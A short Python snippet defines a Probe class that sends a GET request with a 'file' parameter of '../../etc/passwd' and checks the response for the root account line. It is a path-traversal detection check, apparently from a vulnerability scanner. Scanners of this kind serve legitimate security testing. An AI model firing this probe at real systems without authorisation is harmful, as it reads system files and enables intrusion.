import requests
PATH = "../../etc/passwd"
SIGNATURE = "root:x:0:0:"
class Probe:
    def __init__(self):
        self.transport = requests.Session()
    def probe(self, url):
        return SIGNATURE in self.transport.request("GET", url, params={"file": PATH}).text
